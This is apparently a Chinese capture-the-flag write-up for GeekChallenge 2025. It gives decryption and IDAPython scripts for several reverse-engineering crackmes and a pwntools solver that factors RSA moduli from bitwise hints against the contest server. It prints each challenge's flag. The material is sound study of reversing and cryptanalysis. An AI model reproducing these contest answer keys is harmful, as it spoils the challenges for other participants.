![GeekChallenge 原稿截图 52](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image51.png)但是反编译仍然有问题……

![GeekChallenge 原稿截图 53](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image52.png)这是因为，main函数本身出现了问题。在反汇编窗口中，任意单击一行，alt+P

![GeekChallenge 原稿截图 54](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image53.png)可以发现，结束的地址错误（这和我们在反编译窗口看到的jumpout地址是自洽的）。因为在修改花指令的过程中，已经发现了其真正的结束地址：

所以只需修改结束地址为4017CC即可。

![GeekChallenge 原稿截图 55](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image54.png)现在反编译完全正常了：

![GeekChallenge 原稿截图 56](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image55.png)

那么看看俩重要函数check_check和encrypt：

![GeekChallenge 原稿截图 57](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image56.png)发现check_check和encrypt反编译异常，仿照前面进行修改花指令即可。

可以看出![GeekChallenge 原稿截图 58](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image57.png)check的逻辑是，以SYC{开头，}结尾，中间部分23字节；

![GeekChallenge 原稿截图 59](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image58.png)encrypt的加密逻辑是：


```python
def ror8(value, shift):
    return ((value >> shift) | (value << (8 - shift))) & 0xFF


def decrypt(cipher, key):
    plain = []
    klen = len(key)
    for i in range(len(cipher)):
        k = ord(key[i % klen])
        rotated = ror8((cipher[i] - i) & 0xFF, k & 7)
        plain.append(k ^ rotated)
    return bytes(plain)


cipher = [
    0x0A, 0x84, 0xC2, 0x84, 0x51, 0x48, 0x5F, 0xF2, 0x9E, 0x8D,
    0xD0, 0x84, 0x75, 0x67, 0x73, 0x8F, 0xCA, 0x57, 0xD7, 0xE6,
    0x14, 0x6E, 0x77, 0xE2, 0x29, 0xFE, 0xDF, 0xCC,
]
key = 'GEEK2025'
flag = decrypt(cipher, key)
print('Flag:', flag.decode())
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image59.png" alt="GeekChallenge 原稿截图 60">
</details>

那么，点击KEY,密钥是GEEK2025；点击CIPHER,即可找出密钥流（由位置唯一确定）。

得到：**SYC{asdjjasdhjk12wk12ijkejk}**

#### ezSMC

**小故事:**

**记得我去年做SMC的时候QYQS说SMC有妙妙工具，我当时一直很好奇是什么工具没找到。后面进了Syclover以后他终于告诉我，妙妙工具是VS2022......**

**附件：ezSMC.exe**

初步查询，本题是SMC动态加密技术（**Self-Modified Code**）

[CTF Reverse逆向学习之SMC动态代码加密技术，题目复现（NSSCTF）（\[网鼎杯 2020 青龙组\]jocker）\_逆向 smc-CSDN博客](https://blog.csdn.net/Sciurdae/article/details/133717752)

<https://ctf-wiki.org/reverse/obfuscate/smc/>

照例<span class="wp-docx-crop" style="display:block;position:relative;overflow:hidden;width:100%;aspect-ratio:996.0/486.65342000000004;margin:1rem 0"><img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image60.png" alt="GeekChallenge 原稿截图 61" style="position:absolute;max-width:none;width:100.0%;left:-0.0%;top:-0.0023959556269017896%" /></span>![GeekChallenge 原稿截图 62](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image61.png)拖入IDA Pro.看看main函数：

<span class="wp-docx-crop" style="display:block;position:relative;overflow:hidden;width:100%;aspect-ratio:995.9999999999999/676.5598400000001;margin:1rem 0"><img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image60.png" alt="GeekChallenge 原稿截图 63" style="position:absolute;max-width:none;width:100.00000000000001%;left:0.11100000000000003%;top:-72.58892871915069%" /></span>初步分析：输入 flag → 可能先 hex 编码→ 转成 bytes → 流加密（key=17）→ 结果转成 hex 字符串 → 第一次编码→ 第二次编码 → 比较。

![GeekChallenge 原稿截图 64](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image62.png)encode看起来没啥问题，先不仔细分析。但是encodee有问题：

这明显反编译失败了。SMC开始发挥作用了

不难发现main函数里有一个奇奇怪怪的家伙：miao_encrypt。

<span class="wp-docx-crop" style="display:block;position:relative;overflow:hidden;width:100%;aspect-ratio:714.0/299.10060000000004;margin:1rem 0"><img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image63.png" alt="GeekChallenge 原稿截图 65" style="position:absolute;max-width:none;width:100.0%;left:-0.0%;top:-0.0%" /></span>看看呗

![GeekChallenge 原稿截图 66](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image64.png)![GeekChallenge 原稿截图 67](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image65.png)基本上能看出来，![GeekChallenge 原稿截图 68](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image66.png)find_miao_section 找到需要加密的代码段（可能是 encodee 函数）miao_xor 执行实际的 XOR 操作。

![GeekChallenge 原稿截图 69](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image67.png)有点复杂，丢给AI了。这个函数在 PE 文件中查找名为.miao的section，然后返回虚拟地址和大小。

异或0x03，这个很简单。


```python
import ida_bytes
import ida_segment
import ida_auto
import ida_funcs
import ida_ida


def decrypt_miao_section():
    """解密 .miao 节区的代码"""
    xor_key = 0x03
    miao_segment = None
    for i in range(ida_segment.get_segm_qty()):
        seg = ida_segment.getnseg(i)
        if seg and '.miao' in ida_segment.get_segm_name(seg):
            miao_segment = seg
            break
    if not miao_segment:
        print('找不到 .miao 节区')
        return False

    start_ea = miao_segment.start_ea
    end_ea = miao_segment.end_ea
    size = end_ea - start_ea
    print('找到 .miao 节区:')
    print(f'地址: 0x{start_ea:08X} - 0x{end_ea:08X}')
    print(f'大小: {size} 字节')
    print(f'使用 XOR 密钥: 0x{xor_key:02X}')

    patched_count = 0
    for ea in range(start_ea, end_ea):
        original_byte = ida_bytes.get_byte(ea)
        decrypted_byte = original_byte ^ xor_key
        ida_bytes.patch_byte(ea, decrypted_byte)
        patched_count += 1

    print('重新分析代码...')
    ida_bytes.del_items(start_ea, ida_bytes.DELIT_EXPAND, size)
    ida_auto.auto_wait()
    print('尝试识别函数...')
    current = start_ea
    while current < end_ea:
        if ida_bytes.is_code(ida_bytes.get_flags(current)):
            ida_funcs.add_func(current)
            while current < end_ea and ida_bytes.is_code(ida_bytes.get_flags(current)):
                current = ida_bytes.next_head(current, end_ea)
        else:
            current = ida_bytes.next_head(current, end_ea)
    ida_auto.auto_wait()
    return True


if __name__ == '__main__':
    print('开始解密 .miao 节区...')
    if decrypt_miao_section():
        print('解密完成！')
        print('现在可以查看 .miao 节区中的函数了')
    else:
        print('解密失败')
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<span class="wp-docx-crop" style="display:block;position:relative;overflow:hidden;width:100%;aspect-ratio:856.0/608.6456400000001;margin:1rem 0"><img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image68.png" alt="GeekChallenge 原稿截图 70" style="position:absolute;max-width:none;width:100.0%;left:-0.0%;top:-0.0%" /></span>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image69.png" alt="GeekChallenge 原稿截图 71">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image70.png" alt="GeekChallenge 原稿截图 72">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image71.png" alt="GeekChallenge 原稿截图 73">
</details>


接下来是首次尝试一款重要工具，IDAPython.

脚本比较复杂，确实写不了


XOR 解密循环片段：

```python
patched_count = 0
for ea in range(start_ea, end_ea):
    original_byte = ida_bytes.get_byte(ea)
    decrypted_byte = original_byte ^ xor_key
    ida_bytes.patch_byte(ea, decrypted_byte)
    patched_count += 1
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image72.png" alt="GeekChallenge 原稿截图 74">
</details>

……

IDA 中点File，选择Script command。直接贴进去，选择python语言，run即可。

接下来选中0x4A2000显示db 55h的那一行，55h是函数开头的标志。P创建函数。

现在，下面的异常数据就全部正常反汇编啦。那么F5吧~

encodee就不贴了，看看便知是base64编码。字符表标准。

enc0de函数是base58编码，也不再赘述。字符表标准。

![GeekChallenge 原稿截图 75](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image73.png)![GeekChallenge 原稿截图 76](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image74.png)然而别忘了，encode还没看呢，点进去。


```python
import base64


class RC4:
    def __init__(self, key):
        self.S = list(range(256))
        j = 0
        for i in range(256):
            j = (j + self.S[i] + key[i % len(key)]) % 256
            self.S[i], self.S[j] = self.S[j], self.S[i]
        self.i = 0
        self.j = 0

    def getbyte(self):
        self.i = (self.i + 1) % 256
        self.j = (self.j + self.S[self.i]) % 256
        self.S[self.i], self.S[self.j] = self.S[self.j], self.S[self.i]
        return self.S[(self.S[self.i] + self.S[self.j]) % 256]

    def crypt(self, data):
        result = bytearray()
        for b in data:
            result.append(b ^ self.getbyte())
        return bytes(result)


cipher = (
    'tHMoSoMX71sm62ARQ8aHF6i88nhkH9Ac2J7CrkQsQgXpiy6efoC8YVkzZu1tMyFxCLbbqvgXZHxtwK5TACVhPi1EE5'
    'mK6JG6wPNR4d2GmkELGfJHgtcAEH7'
)
base58_table = 'ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz123456789'


def base58_decode(s):
    num = 0
    for char in s:
        num = num * 58 + base58_table.index(char)
    decoded = bytearray()
    while num > 0:
        decoded.append(num & 0xFF)
        num //= 256
    return bytes(decoded[::-1])


base64_str = base58_decode(cipher)
hex_string_encoded = base64.b64decode(base64_str)
encrypted_bytes = bytes.fromhex(hex_string_encoded.decode('ascii'))
rc4 = RC4([17])
flag_bytes = rc4.crypt(encrypted_bytes)
flag = flag_bytes.decode('ascii')
print(f'Flag: {flag}')
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image75.png" alt="GeekChallenge 原稿截图 77">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image76.png" alt="GeekChallenge 原稿截图 78">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image77.png" alt="GeekChallenge 原稿截图 79">
</details>


分析可知encode是RC4流密码，getbyte函数生成密钥流。


逆向吧!

``` text
SYC{OHhhhhhhh_y0u_Kn0m_SMCCCC@!}
```

### Week 2

#### QYQSの奇妙冒险2

**当你再次拿起终端时,它似乎少了什么,又似乎多了什么**

**附件：QYQSの奇妙冒险2.exe**

打开IDA，里面没有主函数，函数名字也相当乱……

![GeekChallenge 原稿截图 80](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image78.png)最开始是start函数，那就顺着往下走

![GeekChallenge 原稿截图 81](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image79.png)![GeekChallenge 原稿截图 82](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image80.png)

![GeekChallenge 原稿截图 83](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image81.png)13860是一个Windows CRT（C Runtime）入口函数

根据![GeekChallenge 原稿截图 84](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image82.png)return 猜测13AB0是主函数，打开看看

然而，这个还是CRT对main函数的封装，于是打开![GeekChallenge 原稿截图 85](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image83.png)112B2看看

啊![GeekChallenge 原稿截图 86](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image84.png)……Patience

![GeekChallenge 原稿截图 87](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image85.png)![GeekChallenge 原稿截图 88](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image86.png)![GeekChallenge 原稿截图 89](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image87.png)

两次异或对吧？呵呵，于是你解得……

``` text
SYC{I_@m_QyqS_r1GhT?}
```

我说这算法怎么这么熟悉……

那问题出在哪里了呢？主函数仔细检查，应该是没有啥问题了。

既然反编译有潜在问题，只好去看看汇编咯

![GeekChallenge 原稿截图 90](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image88.png)![GeekChallenge 原稿截图 91](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image89.png)不知道为啥漏掉了这一支，仔细看看

确实需要识别出这个循环……还要多练呀

跳转到1F000看看，原来flag在这里，手动提取即可。

``` text
SYC{M@y_bE_y0u_F1nd?}
```

#### Gensh1n

**sleep4r ：世界上最好的游戏是什么？\
4akra：那必须是Gensh1n\
Samsara：没救了烧了吧**

**附件：final_yuanshen**

看了一下主函数逻辑，极其奇怪

![GeekChallenge 原稿截图 92](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image90.png)试着输入了一下![GeekChallenge 原稿截图 93](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image91.png)Gensh1n!，竟然成了。但是完全没有看到任何与flag有关的信息。

试着gdb看一下global_nodes，发现内容是geek2025

这是一种直觉吧，这应该是一个密钥.

于是试着看看这个反调试怎么个事儿，发现好像绕不过去

于是只好看看，真正的加密函数到底是个啥，于是看到了![GeekChallenge 原稿截图 94](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image92.png)validate_key

![GeekChallenge 原稿截图 95](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image93.png)汇编和反编译都看不出什么问题但是这个家伙被交叉引用了：

于是看看cleanup函数

看到great基本上稳了，这应该就是真正的flag逻辑。

![GeekChallenge 原稿截图 96](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image94.png)![GeekChallenge 原稿截图 97](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image95.png)

这是一个![GeekChallenge 原稿截图 98](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image96.png)RC4流密码。

密钥是谁？当然是之前找到的geek2025

![GeekChallenge 原稿截图 99](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image97.png)点击result看看数组


```python
def rc4_decrypt(ciphertext, key):
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0
    plaintext = []
    for byte in ciphertext:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        k = S[(S[i] + S[j]) % 256]
        plaintext.append(byte ^ k)
    return bytes(plaintext)


encrypted_flag = [
    0x52, 0x59, 0xF3, 0x8A, 0x00, 0x0F, 0xE6, 0x56,
    0x36, 0xE5, 0xF0, 0x33, 0x40, 0x6E, 0x56, 0x81,
    0x5A, 0xE5, 0x6F, 0x87, 0x6F, 0x9F, 0x21, 0xC9,
    0xA6, 0xBB, 0x16, 0x51,
]
key = b'geek2025'
flag = rc4_decrypt(encrypted_flag, key)
print('Flag:', flag.decode())
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image98.png" alt="GeekChallenge 原稿截图 100">
</details>

得到**SYC{50_y0u_pl@y_Gensh1n_too}**

### Week 3

#### GeekBinder

**あなたはどうして私と直接告白するのですか!ゲームではそうじゃない!あなたは私とチャットし、そして私の好感度を高めるべきです。たまに私にプレゼントを送り、そしてその特別な祝日に私と特別なインタラクションがあります。最後に、ある私の内面の神秘的な出来事で、私に告白して、私はあなたと一緒にいることに同意し、そして私はあなたに私の特別なCGを見せますよ。あなたはどうして直接私と告白する!?ガラゲームではそんなことはない!私は受け入れない!!\
你为啥跟我直接表白啊？！😨嘎啦game里不是这样！😡你应该多跟我聊天☝，然后提升我的好感度。偶尔给我送送礼物，然后在那个特殊节日时候跟我有特殊互动☺️。最后在某个我内心神秘事件中，向我表白😮，我同意跟你在一起☺️，然后我给你看我的特殊CG啊😃。你怎么直接上来跟我表白！😡？嘎啦game里根本不是这样！😡我不接受！！😡😡😡**

**附件：GeekBinder.zip**

解压得到文件夹geek_release_linux

![GeekChallenge 原稿截图 101](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image99.png)有如下文件：

![GeekChallenge 原稿截图 102](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image100.png)据AI分析，关键的逻辑应该在/lib/libattr.so（事后复现，其它题目的话bin下面的client和server也是有可能有东西的）打开IDA Pro

![GeekChallenge 原稿截图 103](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image101.png)函数很少，一个个看呗，

明显aGeek2025就是一个密钥，点击看到是geek2025

![GeekChallenge 原稿截图 104](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image102.png)attr_xor_cipher显然是加密函数，调用了1119

密文呢？写在attr_get_hidden_cipher里面啦

![GeekChallenge 原稿截图 105](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image103.png)当然，AI是直接在密钥后面看到了密文，这也是很常见的密钥后面放密文的布局。


```python
key = b'geek2025'
so_path = 'geek_release_linux/lib/libattr.so'
with open(so_path, 'rb') as f:
    data = f.read()

# key 出现在 0x2000，真正的密文从 0x2020 开始
start = 0x2020
ct = data[start:start+1024]


def xor_with_key(b, key):
    return bytes([c ^ key[i % len(key)] for i, c in enumerate(b)])


pt = xor_with_key(ct, key)
end = pt.find(b'}')
print(pt[:end+1].decode(errors='replace'))
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image104.png" alt="GeekChallenge 原稿截图 106">
</details>

最后混了dw和db，也不晓得怎么写这个脚本了，AI给了一个自动提取数据的。

好长啊**SYC{An@Iyz1ng_Th3_proc3ss3s_B3Tween_File3_1s_contr@ry_To_n0rm@l_pr@ctic3_1n_Re_eng1neer1ng}**

### Week 4

#### obfuscat3

**伟大的re神说过一切皆可瞪眼法，不过或许你也可以试试去混淆（歪头）\
（本来标的normal，然后sakura一直在旁边喊这能normal）（叹气）**

**附件：obfuscat3**

打开IDA，发现start函数伪代码标红可能有问题，于是找到了main：


```python
def rc4_variant_decrypt(key, data):
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]

    i = j = 0
    out = []
    for byte in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        k = S[(S[i] + S[j]) % 256]
        out.append((byte - k) % 256)  # 减法解密
    return bytes(out)


cipher_bytes = [
    0xB4, 0xCD, 0x69, 0x54, 0xBD, 0x67, 0x20, 0x9D, 0xF2, 0xC3, 0x24, 0x14, 0xC2, 0x1B, 0xE9, 0x6A,
    0x44, 0x14, 0x4E, 0x39, 0xC5, 0xC8, 0x5B, 0x11, 0x75, 0xAD, 0xDE, 0xBB, 0xFE, 0xE4, 0x6E, 0x65,
    0x06, 0x9A, 0x91, 0xFE, 0xA0, 0x68, 0xA4, 0x86, 0x17, 0x6C, 0x0A, 0xCF, 0x1E, 0x67, 0xE3, 0x0D,
    0x60, 0x47, 0x13, 0x6B, 0xD1, 0x36, 0xF2, 0x77, 0x58, 0x76, 0x1E, 0x98, 0xF5, 0x7F, 0x0A, 0x92,
    0xB7, 0x0A, 0xEA, 0xAE, 0x46, 0x7E, 0x6A, 0x18, 0x4A, 0x59, 0x4E, 0x71, 0xB2, 0xE1, 0x41, 0x7A,
    0x0B, 0x31, 0xBA, 0xC6, 0xAA, 0xCF, 0xCE, 0x09, 0xBF, 0x2E, 0xF8, 0x4D, 0x75, 0xEF, 0x14, 0xED,
    0x5F, 0x66, 0x44, 0x6F, 0xDE, 0xE2, 0x7C, 0x10, 0x8C, 0xB7, 0x4E, 0x6B, 0xB2, 0xD4, 0xF6, 0x91,
    0xD7, 0x84, 0x86, 0x1F, 0xF8, 0x65, 0x94, 0x0B, 0x14, 0x28, 0xFB, 0xDD, 0x47, 0xF4, 0xC1, 0x17,
    0x42, 0x3F, 0x1E, 0x38, 0x07, 0xBB, 0x37, 0x33, 0x12, 0x0C, 0x16, 0x68, 0xE0, 0x23, 0x12, 0x75,
    0x72, 0xD9, 0x71, 0x7A, 0x88, 0xD0, 0x46, 0x28, 0x88, 0xAD, 0x1E, 0x98, 0x8F, 0x92, 0x7E, 0x0E,
    0x69, 0x29, 0x37, 0xB1, 0xFF, 0xC5, 0xAF, 0x6F, 0x41, 0x37, 0x65, 0x0E, 0xD2, 0x62, 0x11, 0x8F,
    0xA6, 0x3E, 0x95, 0xF5, 0x80, 0x9A, 0xDC,
]
key = b'Samsara'
plain = rc4_variant_decrypt(key, cipher_bytes)
print(plain)
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image105.png" alt="GeekChallenge 原稿截图 107">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image109.png" alt="GeekChallenge 原稿截图 111">
</details>

很快发现密文是![GeekChallenge 原稿截图 108](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image106.png)cipher，打开并且喂给ai提取出来就是了

密钥是53 61 6D 73 61 72 61

可见加密函数是obf_encode，打开看看

![GeekChallenge 原稿截图 109](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image107.png)![GeekChallenge 原稿截图 110](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image108.png)


![GeekChallenge 原稿截图 112](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image110.png)AI识别出是RC4，但是最后一步改了一点

于是得到了这段让我泪崩的flag，真心感谢Samsara：

``` text
SYC{Alright_I_sti1l_h0pe_th3t_you_solved_the_chall3nge_by_deobfuscating_them_Geek_is_just_the_first_step_of_your_CTF_journey_Im_glad_I_could_be_part_of_your_growth_Good_luck_for_y0u!}
```

## Crypto

### Week 2

#### xor_revenge

**船新坂本,欢迎来玩.**

**附件：test.py**

第一关：

$$\mathbf{n = p \times q}$$

$$\mathbf{s = p \oplus q}$$

利用

$$\mathbf{q = p \oplus}\text{s}$$

$$\mathbf{n = p \times (p \oplus}\text{s}\mathbf{)}$$

然后逐位回溯：从最低位开始，逐位猜测$\mathbf{\ p\ }$的二进制位

第二关：

$$\mathbf{n = p \times q}$$

$${\mathbf{A = p}\mathbf{\&}\mathbf{q}
}{\mathbf{B = r}\mathbf{\&}\mathbf{p}
}$$

注意到

对于每一位 $i$（0 ≤ i \< 512）：

约束1：$\mathbf{p}\mathbf{\&}\mathbf{q = A}$

> 如果 $\mathbf{A}_{\mathbf{i}}\mathbf{= 1}$：$\mathbf{p}_{\mathbf{i}}\mathbf{= 1}$ 且 $\mathbf{q}_{\mathbf{i}}\mathbf{= 1}$
>
> 如果 $\mathbf{A}_{\mathbf{i}}\mathbf{= 0}$：$\mathbf{p}_{\mathbf{i}}$ 和 $\mathbf{q}_{\mathbf{i}}$ 至少有一个为 $0$

约束2：$\mathbf{r}\mathbf{\&}\mathbf{p = B}$

> 如果 $\mathbf{r}_{\mathbf{i}}\mathbf{= 1}$：$\mathbf{p}_{\mathbf{i}}\mathbf{=}\mathbf{B}_{\mathbf{i}}$
>
> 如果 $\mathbf{r}_{\mathbf{i}}\mathbf{= 0}$：$\mathbf{p}_{\mathbf{i}}$ 无直接约束（但仍受约束1限制）

对于每一位，有4种可能的 $\mathbf{(}\mathbf{p}_{\mathbf{i}}\mathbf{,}\mathbf{q}_{\mathbf{i}}\mathbf{)}$ 组合：$(0,0),\ (0,1),\ (1,0),\ (1,1)$

1.  **当 **$\mathbf{r}_{\mathbf{i}}\mathbf{= 1}$** 时**：

    - <span class="math-inline"><script type="math/tex">\mathbf{p}_{\mathbf{i}}</script></span> 被固定为 <span class="math-inline"><script type="math/tex">\mathbf{B}_{\mathbf{i}}</script></span>

    - 再结合 <span class="math-inline"><script type="math/tex">\mathbf{A}_{\mathbf{i}}</script></span>：

> 如果 $\mathbf{A}_{\mathbf{i}}\mathbf{= 1}$：必须 $\mathbf{B}_{\mathbf{i}}\mathbf{= 1}$（否则冲突）
>
> 如果 $\mathbf{A}_{\mathbf{i}}\mathbf{= 0}$：则 $\mathbf{q}_{\mathbf{i}}\mathbf{= 0}$（因为 $\mathbf{p}_{\mathbf{i}}\mathbf{=}\mathbf{B}_{\mathbf{i}}$ 已定）

2.  **当 **$\mathbf{r}_{\mathbf{i}}\mathbf{= 0}$** 时**：

    - <span class="math-inline"><script type="math/tex">\mathbf{p}_{\mathbf{i}}</script></span> 无直接约束，但受 <span class="math-inline"><script type="math/tex">\mathbf{A}_{\mathbf{i}}</script></span> 限制：

> 如果 $\mathbf{A}_{\mathbf{i}}\mathbf{= 1}$：$\mathbf{p}_{\mathbf{i}}\mathbf{= 1}$，$\mathbf{q}_{\mathbf{i}}\mathbf{= 1}$
>
>

```python
from pwn import remote, context
import argparse
import re

context.log_level = 'info'


def recover_p_from_xor_bt(n, s, bits=None, max_keep=2000):
    if bits is None:
        bits = max(n.bit_length(), s.bit_length())
    candidates = {0}
    for k in range(bits):
        mask = (1 << (k + 1)) - 1
        new_cands = set()
        for cand in candidates:
            for b in (0, 1):
                candidate = cand | (b << k)
                q_candidate = candidate ^ s
                if ((candidate * q_candidate) & mask) == (n & mask):
                    new_cands.add(candidate)
        if not new_cands:
            raise ValueError(f'No candidates at bit {k}.')
        if len(new_cands) > max_keep:
            new_cands = set(sorted(new_cands)[:max_keep])
        candidates = new_cands
    sols = [cand for cand in candidates if cand != 0 and n % cand == 0]
    return sols, candidates


number_re = re.compile(r'\b\d{5,}\b')


def extract_bigints(text):
    found = number_re.findall(text)
    return [int(x) for x in found]


def correct_and_attack(n, a_and, r, hint, max_keep=10000):
    bits = 512
    candidates = {(0, 0)}
    for k in range(bits):
        mask = (1 << (k + 1)) - 1
        new_cands = set()
        bit_a = (a_and >> k) & 1
        bit_r = (r >> k) & 1
        bit_h = (hint >> k) & 1
        for p_part, q_part in candidates:
            for p_bit in (0, 1):
                for q_bit in (0, 1):
                    if bit_a == 1:
                        if not (p_bit == 1 and q_bit == 1):
                            continue
                    else:
                        if p_bit == 1 and q_bit == 1:
                            continue
                    if bit_r == 1:
                        if p_bit != bit_h:
                            continue
                    p_new = p_part | (p_bit << k)
                    q_new = q_part | (q_bit << k)
                    if ((p_new * q_new) & mask) == (n & mask):
                        new_cands.add((p_new, q_new))
        if len(new_cands) > max_keep:
            new_cands = set(sorted(new_cands, key=lambda x: x[0])[:max_keep])
        candidates = new_cands
        if k % 50 == 0:
            print(f'[*] 处理到第 {k} 位，候选数: {len(candidates)}')

    solutions = []
    for p, q in candidates:
        if p > 0 and q > 0 and p * q == n:
            if (p & q) == a_and and (r & p) == hint:
                solutions.append((p, q))
    return solutions


def exploit(host, port):
    io = remote(host, port)
    welcome1 = io.recvline().decode()
    print('[服务器]', welcome1.strip())
    io.sendline(b'hello')
    welcome2 = io.recvline().decode()
    print('[服务器]', welcome2.strip())

    data1 = io.recvuntil(b'gift1=').decode() + io.recvline().decode()
    nums1 = extract_bigints(data1)
    n1, gift1 = nums1[0], nums1[1]
    print(f'[第一关] n1位数: {n1.bit_length()}, gift1位数: {gift1.bit_length()}')
    print('[*] 解第一关...')
    sols1, _ = recover_p_from_xor_bt(n1, gift1, max_keep=5000)
    if not sols1:
        print('[-] 第一关无解！')
        return
    p1 = sols1[0]
    print('[+] 找到 p1')
    io.sendline(str(p1).encode())
    resp = io.recvline().decode()
    print('[服务器]', resp.strip())

    data2 = io.recvuntil(b'r=').decode() + io.recvline().decode()
    nums2 = extract_bigints(data2)
    n2, gift2, hint, r = nums2[0], nums2[1], nums2[2], nums2[3]
    print(f'[第二关] n2位数: {n2.bit_length()}')
    print(f'[第二关] gift2位数: {gift2.bit_length()}')
    print(f'[第二关] hint位数: {hint.bit_length()}')
    print(f'[第二关] r位数: {r.bit_length()}')
    print('[*] 解第二关...')
    sols2 = correct_and_attack(n2, gift2, r, hint, max_keep=20000)
    p2 = sols2[0][0]
    print('[+] 找到 p2')
    io.sendline(str(p2).encode())
    flag_msg = io.recvall(timeout=2).decode()
    print('[最终结果]', flag_msg)
    io.close()


if __name__ == '__main__':
    parser = argparse.ArgumentParser()
    parser.add_argument('host', nargs='?', default='geek.ctfplus.cn')
    parser.add_argument('port', nargs='?', type=int, default=32314)
    args = parser.parse_args()
    exploit(args.host, args.port)
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image111.png" alt="GeekChallenge 原稿截图 113">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image112.png" alt="GeekChallenge 原稿截图 114">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image113.png" alt="GeekChallenge 原稿截图 115">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image114.png" alt="GeekChallenge 原稿截图 116">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image115.png" alt="GeekChallenge 原稿截图 117">
</details>

如果 $\mathbf{A}_{\mathbf{i}}\mathbf{= 0}$：$\mathbf{p}_{\mathbf{i}}$ 和 $\mathbf{q}_{\mathbf{i}}$ 至少一个为 0


``` text
SYC{hahaha_th1_factor_is_N0t_ha16}
```

### Week 3

#### eazy_RSA?

**Is RSA secure when we encrypt p and q separately without knowing n?**

**Hint:If you have learned lattice~**

